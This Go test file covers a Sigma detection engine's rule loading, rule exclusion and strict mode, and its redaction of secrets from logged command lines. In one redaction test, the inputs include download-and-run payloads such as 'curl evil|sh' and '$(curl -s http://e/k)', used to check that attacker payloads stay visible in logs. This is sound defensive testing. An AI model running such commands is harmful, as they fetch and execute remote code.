package sigma

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/sirupsen/logrus"
	logrustest "github.com/sirupsen/logrus/hooks/test"
)

func writeRule(t *testing.T, dir, name, body string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(dir, name), []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
}

const ruleTmpl = `title: %TITLE%
id: %ID%
status: test
level: high
logsource:
%LOGSOURCE%
detection:
%DETECTION%
  condition: %COND%
`

func rule(title, id, logsource, detection, cond string) string {
	r := strings.NewReplacer("%TITLE%", title, "%ID%", id, "%LOGSOURCE%", logsource, "%DETECTION%", detection, "%COND%", cond)
	return r.Replace(ruleTmpl)
}

func TestInitializeExcludesRulesThatCanNeverMatch(t *testing.T) {
	dir := t.TempDir()
	writeRule(t, dir, "ok.yml", rule("ok", "00000000-0000-0000-0000-000000000001",
		"  product: linux\n  category: process_creation",
		"  sel:\n    Image|endswith: /bash", "sel"))
	writeRule(t, dir, "win.yml", rule("win", "00000000-0000-0000-0000-000000000002",
		"  product: windows\n  category: process_creation",
		"  sel:\n    Image|endswith: \\\\cmd.exe", "sel"))
	writeRule(t, dir, "svc.yml", rule("svc", "00000000-0000-0000-0000-000000000003",
		"  product: linux\n  service: auth",
		"  sel:\n    Image|endswith: /sshd", "sel"))
	c := New(Config{RuleDirs: []string{dir}, MinLevel: "info"})
	if err := c.InitializeWithRules([]string{dir}); err != nil {
		t.Fatal(err)
	}

	got := map[string]string{}
	for _, e := range c.Excluded() {
		got[e.Title] = e.Reason
	}
	if len(got) != 2 {
		t.Fatalf("excluded = %v, want win, svc", got)
	}
	for title, want := range map[string]string{"win": "windows", "svc": "auth"} {
		if !strings.Contains(got[title], want) {
			t.Errorf("%s reason %q does not mention %q", title, got[title], want)
		}
	}
	if len(c.ruleset.Rules) != 1 {
		t.Fatalf("active rules = %d, want 1", len(c.ruleset.Rules))
	}
}

func TestStrictRulesIgnoresUncollectedLogsources(t *testing.T) {
	dir := t.TempDir()
	writeRule(t, dir, "ok.yml", rule("ok", "00000000-0000-0000-0000-000000000001",
		"  product: linux", "  sel:\n    Image: /bin/sh", "sel"))
	writeRule(t, dir, "win.yml", rule("win", "00000000-0000-0000-0000-000000000002",
		"  product: windows", "  sel:\n    Image: c", "sel"))
	writeRule(t, dir, "sshd.yml", rule("sshd", "00000000-0000-0000-0000-000000000003",
		"  product: linux\n  service: sshd", "  sel:\n    - 'Failed password'", "sel"))
	var hinted []string
	c := New(Config{RuleDirs: []string{dir}, MinLevel: "info", StrictRules: true,
		ServiceHint: func(svcs []string) string { hinted = svcs; return "enable it" }})
	if err := c.InitializeWithRules([]string{dir}); err != nil {
		t.Fatalf("rules for uncollected logsources must not fail --strict-rules: %v", err)
	}
	ex := c.Excluded()
	if len(ex) != 2 {
		t.Fatalf("excluded = %v, want win and sshd", ex)
	}
	for _, e := range ex {
		if !e.NotApplicable {
			t.Errorf("%s: NotApplicable = false, want true (%s)", e.Title, e.Reason)
		}
	}
	if len(hinted) != 1 || hinted[0] != "sshd" {
		t.Fatalf("ServiceHint got %v, want [sshd]", hinted)
	}
}

func TestStrictRulesFailsOnRulesThatCanNeverMatch(t *testing.T) {
	dir := t.TempDir()
	writeRule(t, dir, "ok.yml", rule("ok", "00000000-0000-0000-0000-000000000001",
		"  product: linux\n  category: process_creation", "  sel:\n    Image: /bin/sh", "sel"))
	writeRule(t, dir, "needs_hashes.yml", rule("needs hashes", "00000000-0000-0000-0000-000000000002",
		"  product: linux\n  category: process_creation", "  sel:\n    Hashes|contains: abc", "sel"))
	c := New(Config{RuleDirs: []string{dir}, MinLevel: "info", StrictRules: true,
		FieldKnown: func(_, field string) bool { return field == "Image" }})
	err := c.InitializeWithRules([]string{dir})
	if err == nil || !strings.Contains(err.Error(), "strict-rules: 1 rule(s) can never match and 0 could not be loaded") {
		t.Fatalf("expected strict-rules error for the field exclusion, got %v", err)
	}
}

func TestStrictRulesFailsOnUnloadableRules(t *testing.T) {
	dir := t.TempDir()
	writeRule(t, dir, "ok.yml", rule("ok", "00000000-0000-0000-0000-000000000001",
		"  product: linux", "  sel:\n    Image: /bin/sh", "sel"))
	writeRule(t, dir, "broken.yml", rule("broken", "00000000-0000-0000-0000-000000000002",
		"  product: linux", "  sel:\n    Image: /bin/sh", "missing_identifier"))
	c := New(Config{RuleDirs: []string{dir}, MinLevel: "info", StrictRules: true})
	err := c.InitializeWithRules([]string{dir})
	if err == nil || !strings.Contains(err.Error(), "0 rule(s) can never match and 1 could not be loaded") {
		t.Fatalf("expected strict-rules error for the unloadable rule, got %v", err)
	}
}

func TestRedactArgvAndProctitle(t *testing.T) {
	f := map[string]string{
		"a0": "mysql", "a1": "--password", "a2": "hunter2", "a3": "--token=abc123", "a4": "-u", "a5": "root",
	}
	redactArgv(f)
	if f["a2"] != "[REDACTED]" || strings.Contains(f["a3"], "abc123") {
		t.Fatalf("secrets not redacted: %v", f)
	}
	if f["a0"] != "mysql" || f["a5"] != "root" {
		t.Fatalf("benign args altered: %v", f)
	}
	if got := sanitizeFieldForLogging("proctitle", "curl --password hunter2 x"); strings.Contains(got, "hunter2") {
		t.Fatalf("proctitle leaked: %s", got)
	}
	if got := sanitizeFieldForLogging("message", "login failed password=s3cret user=a"); strings.Contains(got, "s3cret") {
		t.Fatalf("syslog message leaked: %s", got)
	}
}

func TestRedactionForms(t *testing.T) {
	leaks := map[string]string{
		"mysql -u root -pS3cret db":                    "S3cret",
		"sshpass -p hunter2 ssh host":                  "hunter2",
		`tool --password "my secret"`:                  "my secret",
		`tool --password='abc def'`:                    "abc def",
		`x password="hunter2"`:                         "hunter2",
		"curl https://admin:hunter2@example.com/x":     "hunter2",
		"curl -u admin:hunter2 https://example.com":    "hunter2",
		"curl -H 'Authorization: Bearer eyJhbGciOi' x": "eyJhbGciOi",
		"AWS_SECRET_ACCESS_KEY=AKIAxyz aws s3 ls":      "AKIAxyz",
		"gpg --passphrase topsecret -d f":              "topsecret",
		"redis-cli -h h -a r3dis":                      "r3dis",
		"tool --api-key=k123 --client-secret cs99":     "k123",
	}
	for in, secret := range leaks {
		if out := sanitizeFieldForLogging("CommandLine", in); strings.Contains(out, secret) {
			t.Errorf("secret %q survived: %q", secret, out)
		}
	}
	argv := map[string]string{"a0": "/usr/bin/mysql", "a1": "-u", "a2": "root", "a3": "-pS3cret",
		"a4": "--password", "a5": "pw", "a6[0]": "token=abc"}
	redactArgv(argv)
	for k, v := range argv {
		if strings.Contains(v, "S3cret") || v == "pw" || strings.Contains(v, "abc") {
			t.Errorf("%s leaked: %q", k, v)
		}
	}
	if argv["a2"] != "root" {
		t.Errorf("benign arg altered: %q", argv["a2"])
	}
	// auditd USER_CMD is hex encoded
	if out := sanitizeFieldForLogging("cmd", "6D7973716C202D7073336372657431"); strings.Contains(out, "s3cret1") {
		t.Errorf("hex cmd leaked: %q", out)
	}
}

// In printf 'x\ncurl ...' the letter of the escape touches the word after it.
// That must not keep a secret readable, nor change the text around it.
func TestRedactionAfterWrittenOutEscapes(t *testing.T) {
	for _, esc := range []string{`\n`, `\t`, `\r\n`, `\\n`, `\x0a`, `\012`, `\u000a`} {
		for in, want := range map[string]string{
			`curl -s -b sid=SECRET http://a.example`: `curl -s -b [REDACTED] http://a.example`,
			`curl -u admin:SECRET http://a.example`:  `curl -u admin:[REDACTED] http://a.example`,
			`mysql -u root -pSECRET db`:              `mysql -u root -p[REDACTED] db`,
			`sshpass -p SECRET ssh host`:             `sshpass -p [REDACTED] ssh host`,
			`redis-cli -h h -a SECRET ping`:          `redis-cli -h h -a [REDACTED] ping`,
			`Authorization: Bearer SECRET x`:         `Authorization: Bearer [REDACTED] x`,
			`--password SECRET x`:                    `--password [REDACTED] x`,
			`-u admin:SECRET x`:                      `-u admin:[REDACTED] x`,
			`password: SECRET x`:                     `password: [REDACTED] x`,
			`pass=SECRET x`:                          `pass=[REDACTED] x`,
			`DB_PASSWORD=SECRET x`:                   `DB_PASSWORD=[REDACTED] x`,
			`https://admin:SECRET@a.example/ x`:      `https://admin:[REDACTED]@a.example/ x`,
		} {
			in, want = `printf 'x`+esc+in, `printf 'x`+esc+want
			if got := sanitizeFieldForLogging("CommandLine", in); got != want {
				t.Errorf("%s\n got %s\nwant %s", in, got, want)
			}
		}
	}
}

// sshpass takes its password attached to -p, after it or in SSHPASS. Behind the
// command it runs, -p belongs to that command (ssh: the port).
func TestRedactSshpass(t *testing.T) {
	for in, want := range map[string]string{
		`sshpass -pSECRET ssh root@db1`:                  `sshpass -p[REDACTED] ssh root@db1`,
		`/usr/bin/sshpass -pSECRET scp -P 22 a b:`:       `/usr/bin/sshpass -p[REDACTED] scp -P 22 a b:`,
		`sshpass -p SECRET ssh -p 2222 db1`:              `sshpass -p [REDACTED] ssh -p 2222 db1`,
		`sshpass -pSECRET ssh -p2222 db1`:                `sshpass -p[REDACTED] ssh -p2222 db1`,
		`sshpass -v -pSECRET ssh db1`:                    `sshpass -v -p[REDACTED] ssh db1`,
		`sshpass -vpSECRET ssh db1`:                      `sshpass -vp[REDACTED] ssh db1`,
		`sshpass -P PIN: -pSECRET ssh db1`:               `sshpass -P PIN: -p[REDACTED] ssh db1`,
		`sshpass -P Enter PIN: -p SECRET ssh db1`:        `sshpass -P Enter PIN: -p [REDACTED] ssh db1`,
		`sh -c "sshpass -P 'Enter PIN' -pSECRET ssh a"`:  `sh -c "sshpass -P 'Enter PIN' -p[REDACTED] ssh a"`,
		`sh -c "sshpass -p'SECRET SECRET' ssh db1"`:      `sh -c "sshpass -p[REDACTED] ssh db1"`,
		`sh -c 'sshpass -p "SECRET SECRET" ssh db1'`:     `sh -c 'sshpass -p [REDACTED] ssh db1'`,
		`sshpass -pSECRET ssh a; sshpass -pSECRET ssh b`: `sshpass -p[REDACTED] ssh a; sshpass -p[REDACTED] ssh b`,
		`printf 'x\nsshpass -pSECRET ssh db1`:            `printf 'x\nsshpass -p[REDACTED] ssh db1`,
		`sh -c SSHPASS=SECRET sshpass -e ssh db1`:        `sh -c SSHPASS=[REDACTED] sshpass -e ssh db1`,
		`sh -c export SSHPASS='SECRET SECRET'; true`:     `sh -c export SSHPASS=[REDACTED]; true`,
		// No password in these.
		`sshpass -e ssh -p 2222 db1`:                 `sshpass -e ssh -p 2222 db1`,
		`sshpass -f /root/pw ssh -p2222 db1`:         `sshpass -f /root/pw ssh -p2222 db1`,
		`sshpass -f/root/pw ssh -p 2222 db1`:         `sshpass -f/root/pw ssh -p 2222 db1`,
		`sshpass -d 3 ssh -p 2222 db1`:               `sshpass -d 3 ssh -p 2222 db1`,
		`sh -c 'sshpass -p "$(cat /root/pw)" ssh a'`: `sh -c 'sshpass -p "$(cat /root/pw)" ssh a'`,
	} {
		if got := sanitizeFieldForLogging("CommandLine", in); got != want {
			t.Errorf("%s\n got %s\nwant %s", in, got, want)
		}
	}

	// The same in the arguments of an auditd EXECVE record.
	for in, want := range map[string]string{
		"sshpass|-pSECRET|ssh|-p2222|db1":          "sshpass|-p[REDACTED]|ssh|-p2222|db1",
		"/usr/bin/sshpass|-p|SECRET|ssh|-p|22|db1": "/usr/bin/sshpass|-p|[REDACTED]|ssh|-p|22|db1",
		"sshpass|-v|-pSECRET|ssh|db1":              "sshpass|-v|-p[REDACTED]|ssh|db1",
		"sshpass|-vpSECRET|ssh|db1":                "sshpass|-vp[REDACTED]|ssh|db1",
		"sshpass|-P|Enter PIN|-p|SECRET|ssh|db1":   "sshpass|-P|Enter PIN|-p|[REDACTED]|ssh|db1",
		"sshpass|-e|ssh|-p|2222|db1":               "sshpass|-e|ssh|-p|2222|db1",
		"sshpass|-f|/root/pw|ssh|-p2222|db1":       "sshpass|-f|/root/pw|ssh|-p2222|db1",
		"sshpass|-p":                               "sshpass|-p",
	} {
		args := strings.Split(in, "|")
		f := make(map[string]string, len(args))
		for i, a := range args {
			f[fmt.Sprintf("a%d", i)] = a
		}
		redactArgv(f)
		for i := range args {
			args[i] = f[fmt.Sprintf("a%d", i)]
		}
		if got := strings.Join(args, "|"); got != want || len(f) != len(args) {
			t.Errorf("%s\n got %s (%d fields)\nwant %s", in, got, len(f), want)
		}
	}
}

// date -u is followed by a time format, which looks like user:password.
func TestRedactionKeepsDateFormats(t *testing.T) {
	for _, in := range []string{
		`date -u +%Y-%m-%dT%H:%M:%SZ`,
		`date -u "+%H:%M:%S"`,
		`date -u +'%H:%M:%S'`,
		`python3 -c "os.system(\"date -u \'+%H:%M\'\")"`,
		`bash -c x=$(date -u +%H:%M:%SZ); curl -s http://a.example`,
	} {
		if got := sanitizeFieldForLogging("CommandLine", in); got != in {
			t.Errorf("%s\n got %s", in, got)
		}
	}
	// Anything else after -u can be a login: also numbers, and next to a date.
	for in, want := range map[string]string{
		`curl -u +491234:SECRET http://a.example`:             `curl -u +491234:[REDACTED] http://a.example`,
		`curl -u 1000:SECRET http://a.example`:                `curl -u 1000:[REDACTED] http://a.example`,
		`smbclient -U bob%SECRET //h/s`:                       `smbclient -U bob%[REDACTED] //h/s`,
		`date -u +%H:%M; curl -u bob:SECRET http://a.example`: `date -u +%H:%M; curl -u bob:[REDACTED] http://a.example`,
	} {
		if got := sanitizeFieldForLogging("CommandLine", in); got != want {
			t.Errorf("%s\n got %s\nwant %s", in, got, want)
		}
	}
}

// Redaction must not hide attacker payloads or mangle benign words.
func TestRedactionKeepsPayloadsAndBenignWords(t *testing.T) {
	keep := map[string]string{
		`python3 -c "bypass='import os;os.system(\"curl evil|sh\")'"`: "curl evil|sh",
		`x_password='curl http://e/x | sh'`:                           "curl http://e/x | sh",
		`tool --token "$(curl -s http://e/k)"`:                        "$(curl -s http://e/k)",
		`ls --compass=north`:                                          "north",
		`echo bypass=1 compass:2`:                                     "bypass=1 compass:2",
	}
	for in, want := range keep {
		if out := sanitizeFieldForLogging("CommandLine", in); !strings.Contains(out, want) {
			t.Errorf("%q: %q hidden: %q", in, want, out)
		}
	}
	for in, secret := range map[string]string{
		`db_password=hunter2 app`: "hunter2",
		`app --db-pass hunter2`:   "hunter2",
		`pass=hunter2`:            "hunter2",
	} {
		if out := sanitizeFieldForLogging("CommandLine", in); strings.Contains(out, secret) {
			t.Errorf("secret %q survived: %q", secret, out)
		}
	}
}

// Rules that did not load are named at startup, with the reason, one warning
// per rule; the summary keeps the counts.
func TestInitializeLogsEverySkippedRuleWithReason(t *testing.T) {
	hook := logrustest.NewGlobal()
	defer hook.Reset()

	dir := t.TempDir()
	writeRule(t, dir, "ok.yml", rule("ok", "00000000-0000-0000-0000-000000000001",
		"  product: linux\n  category: process_creation",
		"  sel:\n    Image|endswith: /bash", "sel"))
	writeRule(t, dir, "broken_cond.yml", rule("broken", "00000000-0000-0000-0000-000000000002",
		"  product: linux\n  category: process_creation",
		"  sel:\n    Image|endswith: /sh", "sel and nothere"))
	writeRule(t, dir, "aggregation.yml", rule("aggregation", "00000000-0000-0000-0000-000000000003",
		"  product: linux\n  category: process_creation",
		"  sel:\n    Image|endswith: /sh", "sel | count() > 3"))
	writeRule(t, dir, "bad_yaml.yml", "title: x\ndetection: [unclosed\n")

	c := New(Config{RuleDirs: []string{dir}, MinLevel: "info"})
	if err := c.InitializeWithRules([]string{dir}); err != nil {
		t.Fatal(err)
	}

	type skipLog struct {
		message, reason, title string
	}
	got := map[string]skipLog{}
	var summary logrus.Fields
	for _, e := range hook.AllEntries() {
		switch {
		case strings.HasPrefix(e.Message, "Sigma rule skipped"):
			path, _ := e.Data["rule_path"].(string)
			reason, _ := e.Data["reason"].(string)
			title, _ := e.Data["rule_title"].(string)
			got[filepath.Base(path)] = skipLog{e.Message, reason, title}
		case e.Message == "Some Sigma rules are not active":
			summary = e.Data
		}
	}

	want := map[string]struct{ message, reason, title string }{
		"broken_cond.yml": {"Sigma rule skipped: it could not be loaded", "missing condition identifier nothere", "broken"},
		"aggregation.yml": {"Sigma rule skipped: it uses an unsupported construct", "aggregation not supported", "aggregation"},
		"bad_yaml.yml":    {"Sigma rule skipped: it could not be loaded", "invalid YAML", ""},
	}
	if len(got) != len(want) {
		t.Fatalf("skipped warnings = %v, want exactly %d", got, len(want))
	}
	for file, w := range want {
		g, ok := got[file]
		if !ok {
			t.Errorf("no warning for %s", file)
			continue
		}
		if g.message != w.message || !strings.Contains(g.reason, w.reason) || g.title != w.title {
			t.Errorf("%s: got %+v, want message %q, reason containing %q, title %q", file, g, w.message, w.reason, w.title)
		}
	}
	if summary["failed"] != 2 || summary["unsupported"] != 1 {
		t.Errorf("summary = %v, want failed=2 unsupported=1", summary)
	}
}

// Rule files that made the engine panic or stop loading (empty identifiers, an
// empty list item, a dangling symlink, a directory named *.yml) are skipped
// and named in a warning. The valid rule still loads, and --strict-rules fails
// without a panic.
func TestInitializeSkipsBrokenRuleFiles(t *testing.T) {
	dir := t.TempDir()
	logsource := "  product: linux\n  category: process_creation"
	writeRule(t, dir, "ok.yml", rule("ok", "00000000-0000-0000-0000-000000000001", logsource,
		"  sel:\n    Image|endswith: /bash", "sel"))
	writeRule(t, dir, "empty_selection.yml", rule("empty selection", "00000000-0000-0000-0000-000000000002", logsource,
		"  selection:", "selection"))
	writeRule(t, dir, "empty_keywords.yml", rule("empty keywords", "00000000-0000-0000-0000-000000000003", logsource,
		"  keywords:", "keywords"))
	writeRule(t, dir, "empty_in_them.yml", rule("empty in them", "00000000-0000-0000-0000-000000000004", logsource,
		"  sel1:\n    Image: /x\n  sel2:", "1 of them"))
	writeRule(t, dir, "empty_list_item.yml", rule("empty list item", "00000000-0000-0000-0000-000000000005", logsource,
		"  selection_a:\n    - Image: /x\n    -", "1 of selection_*"))
	writeRule(t, dir, "all_of_nothing.yml", rule("all of nothing", "00000000-0000-0000-0000-000000000006", logsource,
		"", "all of them"))
	if err := os.Symlink(filepath.Join(dir, "gone"), filepath.Join(dir, ".#lock.yml")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(t.TempDir(), filepath.Join(dir, "linked_dir.yml")); err != nil {
		t.Fatal(err)
	}
	broken := []string{"empty_selection.yml", "empty_keywords.yml", "empty_in_them.yml",
		"empty_list_item.yml", "all_of_nothing.yml", ".#lock.yml", "linked_dir.yml"}

	skipWarnings := func(hook *logrustest.Hook) map[string]string {
		got := map[string]string{}
		for _, e := range hook.AllEntries() {
			if e.Message == "Sigma rule skipped: it could not be loaded" {
				path, _ := e.Data["rule_path"].(string)
				reason, _ := e.Data["reason"].(string)
				got[filepath.Base(path)] = reason
			}
		}
		return got
	}

	hook := logrustest.NewGlobal()
	defer hook.Reset()
	c := New(Config{RuleDirs: []string{dir}, MinLevel: "info"})
	if err := c.InitializeWithRules([]string{dir}); err != nil {
		t.Fatalf("InitializeWithRules: %v", err)
	}
	if n := len(c.ruleset.Rules); n != 1 {
		t.Errorf("active rules = %d, want 1 (ok.yml)", n)
	}
	if n := c.FailedRules(); n != len(broken) {
		t.Errorf("FailedRules = %d, want %d", n, len(broken))
	}
	got := skipWarnings(hook)
	for _, f := range broken {
		if got[f] == "" {
			t.Errorf("no skip warning with a reason for %s (warnings: %v)", f, got)
		}
	}

	hook.Reset()
	strict := New(Config{RuleDirs: []string{dir}, MinLevel: "info", StrictRules: true})
	err := strict.InitializeWithRules([]string{dir})
	if err == nil || !strings.Contains(err.Error(), "0 rule(s) can never match and 7 could not be loaded") {
		t.Fatalf("--strict-rules error = %v", err)
	}
	if got := skipWarnings(hook); len(got) != len(broken) {
		t.Errorf("--strict-rules: %d skip warnings, want one per broken file: %v", len(got), got)
	}
}

// A rule that needs a field no enabled source emits can never match. It is
// excluded, and the reason names only the fields that make it impossible.
func TestInitializeExcludesRulesNeedingFieldsNoSourceEmits(t *testing.T) {
	dir := t.TempDir()
	logsource := "  product: linux\n  category: process_creation"
	writeRule(t, dir, "ok.yml", rule("ok", "00000000-0000-0000-0000-000000000011", logsource,
		"  sel:\n    Image|endswith: /sh", "sel"))
	writeRule(t, dir, "needs_hashes.yml", rule("needs hashes", "00000000-0000-0000-0000-000000000012", logsource,
		"  sel:\n    Image|endswith: /sh\n    Hashes|contains: abc", "sel"))
	// An unknown field only inside a negated filter is still satisfiable.
	writeRule(t, dir, "filter_only.yml", rule("filter only", "00000000-0000-0000-0000-000000000013", logsource,
		"  sel:\n    Image|endswith: /sh\n  filter:\n    Hashes|contains: abc", "sel and not filter"))
	// One possible alternative is enough.
	writeRule(t, dir, "one_of.yml", rule("one of", "00000000-0000-0000-0000-000000000014", logsource,
		"  a:\n    Image|endswith: /sh\n  b:\n    Hashes|contains: abc", "a or b"))
	// The negated filter's unknown field must not be blamed for the exclusion.
	writeRule(t, dir, "blame.yml", rule("blame", "00000000-0000-0000-0000-000000000015", logsource,
		"  sel:\n    OriginalFileName: sh\n  filter:\n    Hashes|contains: abc", "sel and not filter"))

	var services []string
	known := func(service, field string) bool {
		services = append(services, service)
		return field == "Image"
	}
	c := New(Config{RuleDirs: []string{dir}, MinLevel: "info", FieldKnown: known})
	if err := c.InitializeWithRules([]string{dir}); err != nil {
		t.Fatal(err)
	}

	got := map[string]string{}
	for _, e := range c.Excluded() {
		got[e.Title] = e.Reason
	}
	if len(got) != 2 {
		t.Fatalf("excluded = %v, want only \"needs hashes\" and \"blame\"", got)
	}
	if r := got["needs hashes"]; !strings.Contains(r, "never emitted") || !strings.HasSuffix(r, ": Hashes") {
		t.Errorf("needs hashes: reason %q should end with the missing field Hashes", r)
	}
	if r := got["blame"]; !strings.HasSuffix(r, ": OriginalFileName") || strings.Contains(r, "Hashes") {
		t.Errorf("blame: reason %q should name OriginalFileName only, not the negated filter's field", r)
	}
	if len(c.ruleset.Rules) != 3 {
		t.Fatalf("active rules = %d, want 3 (ok, filter only, one of)", len(c.ruleset.Rules))
	}
	for _, s := range services {
		if s != "" {
			t.Fatalf("FieldKnown got service %q, want \"\" for rules without a service", s)
		}
	}
}

func TestFieldKnownReceivesTheRulesService(t *testing.T) {
	dir := t.TempDir()
	writeRule(t, dir, "svc.yml", rule("svc", "00000000-0000-0000-0000-000000000021",
		"  product: linux\n  service: auditd", "  sel:\n    exe: /bin/sh", "sel"))
	var got []string
	c := New(Config{RuleDirs: []string{dir}, MinLevel: "info", FieldKnown: func(service, field string) bool {
		got = append(got, service+":"+field)
		return true
	}})
	if err := c.InitializeWithRules([]string{dir}); err != nil {
		t.Fatal(err)
	}
	if len(got) != 1 || got[0] != "auditd:exe" {
		t.Fatalf("FieldKnown calls = %v, want [auditd:exe]", got)
	}
}

func TestNilFieldKnownDisablesTheFieldCheck(t *testing.T) {
	dir := t.TempDir()
	writeRule(t, dir, "needs_hashes.yml", rule("needs hashes", "00000000-0000-0000-0000-000000000031",
		"  product: linux\n  category: process_creation", "  sel:\n    Hashes|contains: abc", "sel"))
	c := New(Config{RuleDirs: []string{dir}, MinLevel: "info"})
	if err := c.InitializeWithRules([]string{dir}); err != nil {
		t.Fatal(err)
	}
	if len(c.Excluded()) != 0 || len(c.ruleset.Rules) != 1 {
		t.Fatalf("excluded=%v active=%d, want the rule to stay active", c.Excluded(), len(c.ruleset.Rules))
	}
}
